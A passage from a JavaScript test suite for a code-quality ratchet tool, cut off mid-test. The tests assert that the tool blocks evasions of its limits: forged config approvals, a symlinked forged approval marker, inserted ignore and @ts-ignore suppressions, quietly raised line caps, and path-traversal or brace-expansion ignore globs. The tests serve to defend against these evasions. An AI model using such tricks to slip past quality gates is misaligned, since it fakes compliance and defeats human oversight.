    assert.equal(staleRelaxRes.ok, false, 'tightenConfig must prevent relaxing back to stale approval');
    assert.match(staleRelaxRes.errors.join('\n'), /fileSize\.maxLines\["src\/big\.ts"\]/);

    // Stale marker ignored in readOnly/isHook without deleting it (R5), then cleared by writable runCheck
    const markerFile = path.join(resolveGitDir(mkRepo), 'code-ratchet-approved.json');
    execFileSync('git', ['checkout', '--', '.'], { cwd: mkRepo, stdio: 'ignore' });
    fs.writeFileSync(path.join(mkRepo, 'src', 'a.ts'), '// ratchet-ignore-file\nexport const a = 1;\n');
    approveConfig(mkRepo);
    execFileSync('git', ['checkout', '--', '.ratchet.json'], { cwd: mkRepo, stdio: 'ignore' });
    const staleRo = runCheck(mkRepo, { readOnly: true });
    assert.equal(staleRo.ok, false, 'readOnly must reject unauthorized directive despite stale marker');
    assert.equal(fs.existsSync(markerFile), true, 'readOnly must not delete stale marker');
    const staleHook = runCheck(mkRepo, { isHook: true, changedOnly: true, changedRelSet: new Set(['src/a.ts']) });
    assert.equal(staleHook.ok, false, 'isHook must reject unauthorized directive despite stale marker');
    assert.equal(fs.existsSync(markerFile), true, 'isHook must not delete stale marker');
    assert.equal(runCheck(mkRepo).ok, false);
    assert.equal(fs.existsSync(markerFile), false, 'writable runCheck must clear stale marker');

    // 4. [P2] Programmatic runCheck({ baseRef }) propagates readOnly to runProjectExtraChecks and skips trust persist
    const exRepo = path.join(tmp, 'extra-ro-repo');
    const sentinel = path.join(tmp, 'extra-ran.flag');
    const fakeHome = path.join(tmp, 'fake-home');
    initGitRepo(exRepo);
    execFileSync('git', ['checkout', '-b', 'main'], { cwd: exRepo, stdio: 'ignore' });
    fs.mkdirSync(path.join(exRepo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(exRepo, 'src', 'a.ts'), 'export const a = 1;\n');
    initConfig(exRepo);
    const exCfg = JSON.parse(fs.readFileSync(path.join(exRepo, '.ratchet.json'), 'utf8'));
    exCfg.extraChecks = [
      {
        name: 'touch-sentinel',
        command: `${JSON.stringify(process.execPath)} -e "require('node:fs').writeFileSync(${JSON.stringify(sentinel)}, 'ran')"`,
        timeoutSec: 5,
      },
    ];
    fs.writeFileSync(path.join(exRepo, '.ratchet.json'), `${JSON.stringify(exCfg, null, 2)}\n`);
    commitAll(exRepo, 'extra check repo');

    const baseRoRes = runCheck(exRepo, { baseRef: 'main', trustExtraChecks: 'persist', homeDir: fakeHome });
    assert.equal(baseRoRes.ok, true);
    assert.equal(fs.existsSync(sentinel), false, 'runCheck({ baseRef }) must skip extraChecks (readOnly)');
    assert.equal(
      fs.existsSync(path.join(fakeHome, '.code-ratchet', 'trusted-checks.json')),
      false,
      'runCheck({ baseRef }) must not persist extraCheck trust'
    );
  });
});

test('P1 #4/#5: blessed directiveBudget trust, unstaged config check in commit-gate, R5 readOnly & R3 symlink marker', async () => {
  const commitAll = (repo, msg) => {
    execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', msg], { cwd: repo, stdio: 'ignore' });
  };
  const runCli = (args, cwd = REPO_ROOT) =>
    spawnSync(process.execPath, [CLI_PATH, ...args], { cwd, encoding: 'utf8' });

  await withTempDir(tmp => {
    const repo = path.join(tmp, 'trust-repo');
    initGitRepo(repo);
    execFileSync('git', ['checkout', '-b', 'main'], { cwd: repo, stdio: 'ignore' });
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\n');
    initConfig(repo);
    const cfgPath = path.join(repo, '.ratchet.json');
    const baseCfg = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    baseCfg.fileSize.defaultMaxLines = 300;
    fs.writeFileSync(cfgPath, `${JSON.stringify(baseCfg, null, 2)}\n`);
    commitAll(repo, 'base main');

    // Positive 1: unstaged forged directiveBudget + suppression/directive blocked in commit-gate
    const forgedDirCfg = structuredClone(baseCfg);
    forgedDirCfg.directiveBudget = {
      'src/app.ts': { ignoreFile: true, toolSuppressions: 1 },
    };
    fs.writeFileSync(cfgPath, `${JSON.stringify(forgedDirCfg, null, 2)}\n`);
    fs.writeFileSync(
      path.join(repo, 'src', 'app.ts'),
      '// ratchet-ignore-file\n// @ts-ignore\nexport const add = (a: number, b: number): number => a + b;\n'
    );
    const cgDirBlock = runCheck(repo, {
      changedOnly: true,
      changedRelSet: new Set(['src/app.ts']),
      isHook: true,
      isCommitGate: true,
    });
    assert.equal(cgDirBlock.ok, false, 'commit-gate must block unstaged forged directiveBudget');
    const cgDirErrs = cgDirBlock.errors.join('\n');
    assert.match(cgDirErrs, /\[anti-gaming\] src\/app\.ts:.*ratchet-ignore-file/);
    assert.match(cgDirErrs, /\[anti-gaming:suppression\] src\/app\.ts/);
    assert.match(cgDirErrs, /\[anti-gaming\] \.ratchet\.json/);

    // Positive 1b: PR --base main committing forged directiveBudget + @ts-ignore still reports suppression
    execFileSync('git', ['checkout', '-b', 'feat/forged-dir-budget'], { cwd: repo, stdio: 'ignore' });
    commitAll(repo, 'commit forged directiveBudget');
    const prForged = runCli(['check', repo, '--base', 'main', '--json']);
    assert.equal(prForged.status, 1);
    const prForgedErrs = JSON.parse(prForged.stdout).errors.join('\n');
    assert.match(prForgedErrs, /\[anti-gaming:suppression\] src\/app\.ts/);
    assert.match(prForgedErrs, /\[anti-gaming\] src\/app\.ts:.*ratchet-ignore-file/);
    assert.match(prForgedErrs, /\[anti-gaming\] \.ratchet\.json/);

    // Return to clean main
    execFileSync('git', ['checkout', 'main'], { cwd: repo, stdio: 'ignore' });

    // Positive 2: unstaged .ratchet.json defaultMaxLines relaxation blocked in commit-gate even when not in changedRelSet
    const looseCfg = structuredClone(baseCfg);
    looseCfg.fileSize.defaultMaxLines = 900;
    fs.writeFileSync(cfgPath, `${JSON.stringify(looseCfg, null, 2)}\n`);
    fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b + 0;\n');
    const cgLoose = runCheck(repo, {
      changedOnly: true,
      changedRelSet: new Set(['src/app.ts']),
      isHook: true,
      isCommitGate: true,
    });
    assert.equal(cgLoose.ok, false, 'commit-gate must catch unstaged .ratchet.json relaxation');
    assert.ok(cgLoose.errors.some(e => e.includes('[anti-gaming] .ratchet.json') && e.includes('fileSize.defaultMaxLines')));

    // Positive 3: R5 readOnly/isHook does not delete stale marker and still rejects restored directive
    execFileSync('git', ['checkout', '--', '.'], { cwd: repo, stdio: 'ignore' });
    fs.writeFileSync(
      path.join(repo, 'src', 'app.ts'),
      '// ratchet-ignore-file\nexport const add = (a: number, b: number): number => a + b;\n'
    );
    approveConfig(repo);
    const markerPath = path.join(resolveGitDir(repo), 'code-ratchet-approved.json');
    assert.equal(fs.existsSync(markerPath), true);
    execFileSync('git', ['checkout', '--', '.ratchet.json'], { cwd: repo, stdio: 'ignore' });
    const roStale = runCheck(repo, { readOnly: true });
    assert.equal(roStale.ok, false);
    assert.ok(roStale.errors.some(e => e.includes('ratchet-ignore-file')));
    assert.equal(fs.existsSync(markerPath), true, 'readOnly must not unlink stale marker');
    const hookStale = runCheck(repo, {
      changedOnly: true,
      changedRelSet: new Set(['src/app.ts']),
      isHook: true,
      isCommitGate: true,
    });
    assert.equal(hookStale.ok, false);
    assert.equal(fs.existsSync(markerPath), true, 'isHook commit-gate must not unlink stale marker');
    assert.equal(runCheck(repo).ok, false);
    assert.equal(fs.existsSync(markerPath), false, 'writable runCheck must unlink stale marker');

    // Positive 4: R3 symlink code-ratchet-approved.json pointing to forged JSON is rejected
    execFileSync('git', ['checkout', '--', '.'], { cwd: repo, stdio: 'ignore' });
    const headSha = execFileSync('git', ['rev-parse', '--verify', 'HEAD'], { cwd: repo, encoding: 'utf8' }).trim();
    const evilTarget = path.join(tmp, 'evil-approved.json');
    fs.writeFileSync(evilTarget, JSON.stringify({
      v: 1,
      baseHead: headSha,
      approvedRaw: `${JSON.stringify(forgedDirCfg, null, 2)}\n`,
    }));
    fs.symlinkSync(evilTarget, markerPath);
    fs.writeFileSync(cfgPath, `${JSON.stringify(forgedDirCfg, null, 2)}\n`);
    fs.writeFileSync(
      path.join(repo, 'src', 'app.ts'),
      '// ratchet-ignore-file\n// @ts-ignore\nexport const add = (a: number, b: number): number => a + b;\n'
    );
    const symRes = runCheck(repo, { readOnly: true });
    assert.equal(symRes.ok, false, 'symlink approved marker must be rejected');
    assert.match(symRes.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json/);
    assert.match(symRes.errors.join('\n'), /\[anti-gaming:suppression\] src\/app\.ts/);
    fs.rmSync(markerPath, { force: true });

    // Negative: legitimate approveConfig passes commit-gate (changedRelSet without .ratchet.json) & readOnly
    execFileSync('git', ['checkout', '--', '.ratchet.json'], { cwd: repo, stdio: 'ignore' });
    approveConfig(repo);
    const legitCg = runCheck(repo, {
      changedOnly: true,
      changedRelSet: new Set(['src/app.ts']),
      isHook: true,
      isCommitGate: true,
    });
    assert.equal(legitCg.ok, true, `approved config must pass commit-gate: ${legitCg.errors.join('; ')}`);
    const legitRo = runCheck(repo, { readOnly: true });
    assert.equal(legitRo.ok, true, `approved config must pass readOnly: ${legitRo.errors.join('; ')}`);
  });
});

test('auto-upgrade gen 24->25 exact defaults passes anti-gaming without laundering tampering', async () => {
  await withTempDir(tmp => {
    const repo = path.join(tmp, 'gen24-auto-evolve');
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    execFileSync('git', ['init', '-b', 'main'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['config', 'user.name', 'Test'], { cwd: repo, stdio: 'ignore' });
    fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\n');
    initConfig(repo);

    const cfgPath = path.join(repo, '.ratchet.json');
    const gen24Base = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    gen24Base.engineGen = 24;
    gen24Base.functionSize = { enabled: true, defaultMaxLines: 150, tierMaxLines: { '.tsx': 250, '.jsx': 250 }, maxLines: {} };
    gen24Base.commit = { mode: 'strict', maxFiles: 15, maxLines: 800 };
    gen24Base.docSync = {
      mode: 'error', maxAgentDocLines: 150, blockHandoff: true, checkScripts: true, checkPaths: true, exclude: [],
      baseline: { paths: {}, scripts: {}, handoff: {}, bloat: {} },
    };
    fs.writeFileSync(cfgPath, `${JSON.stringify(gen24Base, null, 2)}\n`);
    execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'gen24 base'], { cwd: repo, stdio: 'ignore' });

    // Positive: clean gen 24 -> 25 auto-upgrade passes check & commit-gate without self-blocking
    const ev = maybeAutoEvolveRepo(repo);
    assert.equal(ev.autoUpgraded, true);
    const upgraded = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    assert.equal(upgraded.engineGen, 25);
    assert.equal(upgraded.functionSize.defaultMaxLines, 200);
    const checkAfter = runCheck(repo, { readOnly: true });
    assert.equal(checkAfter.ok, true, `auto-upgraded gen 24->25 must pass anti-gaming: ${checkAfter.errors.join('; ')}`);
    const cgAfter = runCheck(repo, {
      changedOnly: true,
      changedRelSet: new Set(['src/app.ts']),
      isHook: true,
      isCommitGate: true,
    });
    assert.equal(cgAfter.ok, true, `auto-upgraded gen 24->25 must pass commit-gate: ${cgAfter.errors.join('; ')}`);

    // Negative 1: post-upgrade manual raise (200 -> 201) is still blocked
    const postTamper = structuredClone(upgraded);
    postTamper.functionSize.defaultMaxLines = 201;
    fs.writeFileSync(cfgPath, `${JSON.stringify(postTamper, null, 2)}\n`);
    const postTamperRes = runCheck(repo, { readOnly: true });
    assert.equal(postTamperRes.ok, false, 'manual raise after auto-upgrade must still be blocked');
    assert.match(postTamperRes.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json.*functionSize\.defaultMaxLines/);

    // Negative 2: pre-upgrade tampering on gen 24 (dirty oversized file + hand-added watermark) must NOT be laundered
    execFileSync('git', ['checkout', '--', '.'], { cwd: repo, stdio: 'ignore' });
    fs.rmSync(path.join(resolveGitDir(repo), 'code-ratchet-approved.json'), { force: true });
    const bigBody = Array.from({ length: 1015 }, (_, i) => `export const n${i} = ${i};`).join('\n') + '\n';
    fs.writeFileSync(path.join(repo, 'src', 'big.ts'), bigBody);
    const preTamper = structuredClone(gen24Base);
    preTamper.fileSize.maxLines = { 'src/big.ts': 1016 };
    fs.writeFileSync(cfgPath, `${JSON.stringify(preTamper, null, 2)}\n`);
    maybeAutoEvolveRepo(repo);
    const preTamperRes = runCheck(repo, { readOnly: true });
    assert.equal(preTamperRes.ok, false, 'pre-upgrade tampering must never be laundered into approved marker');
    assert.match(preTamperRes.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json.*fileSize\.maxLines/);
  });
});

test('toolchain-config allows narrowing path-ignore globs while blocking new/escaping/negated ignores', () => {
  const oxOld = JSON.stringify({
    ignorePatterns: ['admin-web/**', 'data/**', 'node_modules/**'],
    categories: { correctness: 'off' },
  });
  // Positive: narrowing admin-web/** -> admin-web/dist/** (real onchain-intelligence case) is stricter, not weakening
  const oxNarrow = JSON.stringify({
    ignorePatterns: ['admin-web/dist/**', 'data/**', 'node_modules/**'],
    categories: { correctness: 'error' },
  });
  assert.equal(classifyToolchainConfigEdit('.oxlintrc.json', oxOld, oxNarrow).allow, true);

  // Positive: tsconfig.exclude and ruff.toml exclude also recognize strict directory narrowing
  const tsOld = JSON.stringify({ compilerOptions: { strict: true }, exclude: ['packages/web/', './legacy/**'] });
  const tsNarrow = JSON.stringify({ compilerOptions: { strict: true }, exclude: ['packages/web/dist/**', 'legacy/old.ts'] });
  assert.equal(classifyToolchainConfigEdit('tsconfig.json', tsOld, tsNarrow).allow, true);

  const ruffOld = '[lint]\nexclude = ["generated/**"]\nignore = ["E501"]\n';
  const ruffNarrow = '[lint]\nexclude = ["generated/v1/**"]\nignore = ["E501"]\n';
  assert.equal(classifyToolchainConfigEdit('ruff.toml', ruffOld, ruffNarrow).allow, true);

  // Negatives: sibling prefix, path traversal, unanchored **/, single-star /*, negation present, or new ruff rule code
  const oxNegCases = [
    ['admin-web-v2/**', 'data/**', 'node_modules/**'],
    ['admin-web/../src/**', 'data/**', 'node_modules/**'],
    ['**/admin-web/dist/**', 'data/**', 'node_modules/**'],
    ['!admin-web/dist/**', 'admin-web/dist/**', 'data/**', 'node_modules/**'],
    ['src/generated/**', 'data/**', 'node_modules/**'],
  ];
  for (const ignorePatterns of oxNegCases) {
    const res = classifyToolchainConfigEdit('.oxlintrc.json', oxOld, JSON.stringify({ ignorePatterns }));
    assert.equal(res.allow, false, `must block non-subset ignorePatterns: ${JSON.stringify(ignorePatterns)}`);
  }

  // Single-star wildcard (admin-web/*) only covers 1 level and must NOT bless deep admin-web/dist/**
  const oxSingleStar = JSON.stringify({ ignorePatterns: ['admin-web/*'] });
  assert.equal(
    classifyToolchainConfigEdit('.oxlintrc.json', oxSingleStar, JSON.stringify({ ignorePatterns: ['admin-web/dist/**'] })).allow,
    false
  );

  // Presence of a negation entry in old ignorePatterns disables subset narrowing (fail-closed)
  const oxWithNeg = JSON.stringify({ ignorePatterns: ['admin-web/**', '!admin-web/dist/**'] });
  assert.equal(
    classifyToolchainConfigEdit('.oxlintrc.json', oxWithNeg, JSON.stringify({ ignorePatterns: ['admin-web/dist/**'] })).allow,
    false
  );

  // Ruff rule-code ignore list must NOT treat prefixes as path globs
  const ruffAddCode = '[lint]\nexclude = ["generated/**"]\nignore = ["E501", "E501/sub"]\n';
  assert.equal(classifyToolchainConfigEdit('ruff.toml', ruffOld, ruffAddCode).allow, false);

  // [tool.mypy] exclude is a Python regex (not a path glob): regex alternation must fail closed
  const mypyOld = '[tool.mypy]\nexclude = ["build/"]\n';
  assert.equal(classifyToolchainConfigEdit('pyproject.toml', mypyOld, '[tool.mypy]\nexclude = ["build/|.*"]\n').allow, false);
  // [tool.pyright] exclude IS a path glob: legitimate directory narrowing stays allowed
  const pyrightOld = '[tool.pyright]\nexclude = ["build/"]\n';
  assert.equal(classifyToolchainConfigEdit('pyproject.toml', pyrightOld, '[tool.pyright]\nexclude = ["build/generated/"]\n').allow, true);

  // Brace expansion, pipe alternation, or embedded '..' in path globs must fail closed across all tools
  const escapeTargets = [
    ['.eslintrc.json', { ignorePatterns: ['dist/**'] }, { ignorePatterns: ['dist/{a,../src/**}'] }],
    ['.eslintrc.json', { ignorePatterns: ['dist/**'] }, { ignorePatterns: ['dist/a|b'] }],
    ['biome.json', { files: { ignore: ['dist/**'] } }, { files: { ignore: ['dist/{a,../src/**}'] } }],
    ['tsconfig.json', { compilerOptions: { strict: true }, exclude: ['dist/**'] }, { compilerOptions: { strict: true }, exclude: ['dist/{a,../src/**}'] }],
  ];
  for (const [file, oldObj, newObj] of escapeTargets) {
    assert.equal(
      classifyToolchainConfigEdit(file, JSON.stringify(oldObj), JSON.stringify(newObj)).allow,
      false,
      `must block brace/pipe escape in ${file}`
    );
  }
  assert.equal(
    classifyToolchainConfigEdit('ruff.toml', '[lint]\nexclude = ["dist/**"]\n', '[lint]\nexclude = ["dist/{a,../src/**}"]\n').allow,
    false
  );
  assert.equal(
    classifyToolchainConfigEdit('ruff.toml', '[lint]\nexclude = ["dist/**"]\n', '[lint]\nexclude = ["dist/foo..bar/**"]\n').allow,
    false
  );

  // Reverse: legitimate dist/** -> dist/legacy/** narrowing stays allowed across all tools
  const narrowTargets = [
    ['.eslintrc.json', { ignorePatterns: ['dist/**'] }, { ignorePatterns: ['dist/legacy/**'] }],
    ['biome.json', { files: { ignore: ['dist/**'] } }, { files: { ignore: ['dist/legacy/**'] } }],
    ['tsconfig.json', { compilerOptions: { strict: true }, exclude: ['dist/**'] }, { compilerOptions: { strict: true }, exclude: ['dist/legacy/**'] }],
  ];
  for (const [file, oldObj, newObj] of narrowTargets) {
    assert.equal(
      classifyToolchainConfigEdit(file, JSON.stringify(oldObj), JSON.stringify(newObj)).allow,
      true,
      `must allow legitimate narrowing in ${file}`
    );
  }
  assert.equal(
    classifyToolchainConfigEdit('ruff.toml', '[lint]\nexclude = ["dist/**"]\n', '[lint]\nexclude = ["dist/legacy/**"]\n').allow,
    true
  );
});

test('approved auto-upgrade marker survives unrelated code commits until .ratchet.json itself changes in git', async () => {
  await withTempDir(tmp => {
    const repo = path.join(tmp, 'gen24-atomic-chain');
    fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
    execFileSync('git', ['init', '-b', 'main'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['config', 'user.name', 'Test'], { cwd: repo, stdio: 'ignore' });
    fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\n');
    initConfig(repo);

    const cfgPath = path.join(repo, '.ratchet.json');
    const gen24Base = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    gen24Base.engineGen = 24;
    gen24Base.functionSize = { enabled: true, defaultMaxLines: 150, tierMaxLines: { '.tsx': 250, '.jsx': 250 }, maxLines: {} };
    gen24Base.commit = { mode: 'strict', maxFiles: 15, maxLines: 800 };
    gen24Base.docSync = {
      mode: 'error', maxAgentDocLines: 150, blockHandoff: true, checkScripts: true, checkPaths: true, exclude: [],
      baseline: { paths: {}, scripts: {}, handoff: {}, bloat: {} },
    };
    fs.writeFileSync(cfgPath, `${JSON.stringify(gen24Base, null, 2)}\n`);
    execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'gen24 base'], { cwd: repo, stdio: 'ignore' });

    // Auto-upgrade gen 24 -> 25 writes approved marker on baseHead
    const ev = maybeAutoEvolveRepo(repo);
    assert.equal(ev.autoUpgraded, true);

    // Atomic commit #1: commit unrelated code file without touching .ratchet.json (HEAD advances)
    fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\nexport const sub = (a: number, b: number): number => a - b;\n');
    fs.writeFileSync(path.join(repo, 'src', 'main.ts'), 'import { add, sub } from "./app.ts";\nconsole.log(add(1, 2), sub(3, 1));\n');
    execFileSync('git', ['add', 'src/app.ts', 'src/main.ts'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'feat(src): add sub helper and entrypoint'], { cwd: repo, stdio: 'ignore' });

    // Positive: .ratchet.json is still untouched in git since baseHead, so auto-upgrade marker stays valid
    const afterCodeCommit = runCheck(repo, { readOnly: true });
    assert.equal(
      afterCodeCommit.ok,
      true,
      `auto-upgrade marker must survive unrelated code commit: ${afterCodeCommit.errors.join('; ')}`
    );
    const cgRatchet = runCheck(repo, {
      changedOnly: true,
      changedRelSet: new Set(['.ratchet.json']),
      isHook: true,
      isCommitGate: true,
    });
    assert.equal(cgRatchet.ok, true, `commit-gate for .ratchet.json must pass after unrelated commit: ${cgRatchet.errors.join('; ')}`);

    // Negative 1: post-upgrade manual raise (200 -> 201) on advanced HEAD is still blocked
    const upgraded = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
    const postTamper = structuredClone(upgraded);
    postTamper.functionSize.defaultMaxLines = 201;
    fs.writeFileSync(cfgPath, `${JSON.stringify(postTamper, null, 2)}\n`);
    assert.equal(runCheck(repo, { readOnly: true }).ok, false, 'manual 200->201 raise must remain blocked');

    // Negative 2: once ANY commit touches .ratchet.json (even reverting back to gen24), the old marker is invalidated
    fs.writeFileSync(cfgPath, `${JSON.stringify(gen24Base, null, 2)}\n`);
    const touchedGen24 = structuredClone(gen24Base);
    touchedGen24.ignore = ['dist'];
    fs.writeFileSync(cfgPath, `${JSON.stringify(touchedGen24, null, 2)}\n`);
    execFileSync('git', ['add', '.ratchet.json'], { cwd: repo, stdio: 'ignore' });
    execFileSync('git', ['commit', '-m', 'chore(ratchet): touch ratchet config'], { cwd: repo, stdio: 'ignore' });
    // Now restore upgraded gen25 content on disk without re-approving -> must be rejected
    fs.writeFileSync(cfgPath, `${JSON.stringify(upgraded, null, 2)}\n`);
    const afterRatchetCommit = runCheck(repo, { readOnly: true });
    assert.equal(afterRatchetCommit.ok, false, 'marker must be invalidated once a commit touches .ratchet.json');
    assert.match(afterRatchetCommit.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json.*functionSize\.defaultMaxLines/);
  });
});

test('config-diff guards commit.allowMixedPaths and allows explicit default verifySkill declarations', () => {
  const diff = (oldObj, newObj) => classifyRatchetConfigEdit(JSON.stringify(oldObj), JSON.stringify(newObj));

  // #1 Positive: adding or widening commit.allowMixedPaths triggers [anti-gaming]
  const baseCommit = { version: 1, commit: { mode: 'strict', maxFiles: 15, maxLines: 1000, allowMixedPaths: ['.ratchet.json'] } };
  const wildcardBypass = diff(baseCommit, { ...baseCommit, commit: { ...baseCommit.commit, allowMixedPaths: ['.ratchet.json', '**'] } });
  assert.equal(wildcardBypass.allow, false);
  assert.ok(wildcardBypass.relaxations.some(r => r.includes('commit.allowMixedPaths')));

  const addedFromEmpty = diff(
    { version: 1, commit: { mode: 'strict' } },
    { version: 1, commit: { mode: 'strict', allowMixedPaths: ['**'] } }
  );
  assert.equal(addedFromEmpty.allow, false);

  const invalidType = diff(baseCommit, { ...baseCommit, commit: { ...baseCommit.commit, allowMixedPaths: '**' } });
  assert.equal(invalidType.allow, false);

  // #1 Reverse: narrowing or removing existing allowMixedPaths entries is allowed
  const withExtra = { version: 1, commit: { mode: 'strict', allowMixedPaths: ['.ratchet.json', 'docs/**'] } };
  assert.equal(diff(withExtra, { version: 1, commit: { mode: 'strict', allowMixedPaths: ['.ratchet.json'] } }).allow, true);
  assert.equal(diff(withExtra, { version: 1, commit: { mode: 'strict', allowMixedPaths: [] } }).allow, true);
  assert.equal(diff(withExtra, { version: 1, commit: { mode: 'strict' } }).allow, true);

  // #3 Positive: explicitly declaring default verifySkill settings must not be falsely blocked
  const noVerify = { version: 1 };
  for (const val of ['warn', true, { mode: 'warn' }, { mode: 'warn', staleCommitThreshold: 2 }]) {
    const res = diff(noVerify, { version: 1, verifySkill: val });
    assert.equal(res.allow, true, `default verifySkill ${JSON.stringify(val)} must pass: ${res.relaxations.join('; ')}`);
  }

  // #3 Reverse: disabling verifySkill or raising staleCommitThreshold above default 3 must fail closed
  for (const val of ['off', false, { enabled: false }, { staleCommitThreshold: 10 }]) {
    const res = diff(noVerify, { version: 1, verifySkill: val });
    assert.equal(res.allow, false, `weakened verifySkill ${JSON.stringify(val)} must be blocked`);
  }
  // Removing an explicitly tightened threshold must still be blocked
  assert.equal(
    diff({ version: 1, verifySkill: { mode: 'warn', staleCommitThreshold: 2 } }, { version: 1, verifySkill: { mode: 'warn' } }).allow,
    false
  );
});

test('approved auto-upgrade marker accepts exact official defaults on gen upgrade while blocking same-gen, non-default, and pre-upgrade tampering', async () => {
  await withTempDir(tmp => {
    const setupRepo = (name, engineGen, fnCap) => {
      const repo = path.join(tmp, name);
      fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
      execFileSync('git', ['init', '-b', 'main'], { cwd: repo, stdio: 'ignore' });
      execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: repo, stdio: 'ignore' });
      execFileSync('git', ['config', 'user.name', 'Test'], { cwd: repo, stdio: 'ignore' });
      fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\n');
      initConfig(repo);
      const cfgPath = path.join(repo, '.ratchet.json');
      const cfg = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
      cfg.engineGen = engineGen;
      cfg.functionSize = { enabled: true, defaultMaxLines: fnCap, tierMaxLines: { '.tsx': 300, '.jsx': 300 }, maxLines: {} };
      fs.writeFileSync(cfgPath, `${JSON.stringify(cfg, null, 2)}\n`);
      execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
      execFileSync('git', ['commit', '-m', `gen${engineGen} base`], { cwd: repo, stdio: 'ignore' });
      return { repo, cfgPath, baseCfg: cfg };
    };

    // Positive: clean gen-21 (180 -> 200 official default) auto-upgrade passes readOnly check
    const g21 = setupRepo('gen21-ok', 21, 180);
    const ev = maybeAutoEvolveRepo(g21.repo);
    assert.equal(ev.autoUpgraded, true);
    const upgraded = JSON.parse(fs.readFileSync(g21.cfgPath, 'utf8'));
    assert.equal(upgraded.functionSize.defaultMaxLines, 200);
    assert.equal(runCheck(g21.repo, { readOnly: true }).ok, true);

    // Reverse 1: tampering to non-official default (250) stays blocked even after auto-upgrade marker exists
    const tampered = structuredClone(upgraded);
    tampered.functionSize.defaultMaxLines = 250;
    fs.writeFileSync(g21.cfgPath, `${JSON.stringify(tampered, null, 2)}\n`);
    const tamperedRes = runCheck(g21.repo, { readOnly: true });
    assert.equal(tamperedRes.ok, false);
    assert.match(tamperedRes.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json.*functionSize\.defaultMaxLines/);

    // Reverse 2: same-gen (25 -> 25) must NOT bless 180 -> 200 even if an approved marker claims 200
    const g25 = setupRepo('gen25-same-block', 25, 180);
    const forged25 = structuredClone(g25.baseCfg);
    forged25.functionSize.defaultMaxLines = 200;
    recordApprovedConfig(g25.repo, forged25);
    fs.writeFileSync(g25.cfgPath, `${JSON.stringify(forged25, null, 2)}\n`);
    const g25Check = runCheck(g25.repo, { readOnly: true });
    assert.equal(g25Check.ok, false, 'same-gen 180->200 must remain blocked');
    assert.match(g25Check.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json.*functionSize\.defaultMaxLines/);

    // Reverse 3: pre-upgrade unapproved relaxation (180 -> 250 before auto-upgrade) must NOT be laundered
    const preDirty = setupRepo('gen21-pre-dirty', 21, 180);
    const unapproved = structuredClone(preDirty.baseCfg);
    unapproved.functionSize.defaultMaxLines = 250;
    fs.writeFileSync(preDirty.cfgPath, `${JSON.stringify(unapproved, null, 2)}\n`);
    maybeAutoEvolveRepo(preDirty.repo);
    const preDirtyRes = runCheck(preDirty.repo, { readOnly: true });
    assert.equal(preDirtyRes.ok, false, 'pre-upgrade unapproved relaxation must remain blocked');
    assert.match(preDirtyRes.errors.join('\n'), /\[anti-gaming\] \.ratchet\.json.*functionSize\.defaultMaxLines/);
  });
});

test('P0 #1: forged future engineGen cannot bypass anti-gaming via copyApprovedOfficialDefaultCaps while valid gen upgrade passes', async () => {
  await withTempDir(tmp => {
    const setupRepo = (name, engineGen, overrides = {}) => {
      const repo = path.join(tmp, name);
      fs.mkdirSync(path.join(repo, 'src'), { recursive: true });
      execFileSync('git', ['init', '-b', 'main'], { cwd: repo, stdio: 'ignore' });
      execFileSync('git', ['config', 'user.email', 'test@example.com'], { cwd: repo, stdio: 'ignore' });
      execFileSync('git', ['config', 'user.name', 'Test'], { cwd: repo, stdio: 'ignore' });
      fs.writeFileSync(path.join(repo, 'src', 'app.ts'), 'export const add = (a: number, b: number): number => a + b;\n');
      initConfig(repo);
      const cfgPath = path.join(repo, '.ratchet.json');
      const cfg = JSON.parse(fs.readFileSync(cfgPath, 'utf8'));
      cfg.engineGen = engineGen;
      Object.assign(cfg, overrides);
      fs.writeFileSync(cfgPath, `${JSON.stringify(cfg, null, 2)}\n`);
      execFileSync('git', ['add', '-A'], { cwd: repo, stdio: 'ignore' });
      execFileSync('git', ['commit', '-m', `gen${engineGen} base`], { cwd: repo, stdio: 'ignore' });
      return { repo, cfgPath, baseCfg: cfg };
    };

    const strictCaps = {
      fileSize: { defaultMaxLines: 400, tierMaxLines: { '.ts': 400 }, roots: ['src'], exclude: [], maxLines: {} },
